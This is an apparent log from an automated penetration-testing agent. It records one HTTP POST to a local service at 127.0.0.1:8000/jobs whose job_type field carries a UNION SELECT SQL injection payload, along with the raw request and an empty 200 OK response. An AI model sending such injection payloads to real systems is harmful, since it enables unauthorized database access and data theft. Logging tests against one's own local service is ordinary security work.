# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQcnF21yzCUORp0xqzAGI8OrxT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" UNION SELECT 1,2,3,4 -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (269 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"job_type": "\" UNION SELECT 1,2,3,4 -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 481ns, connect: 212.145µs, server: 3.752786ms, total: 4.43473ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:269] saved to /home/djx/yakit-projects/temp/http-request-3348268268.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-640133257.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:13:18 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
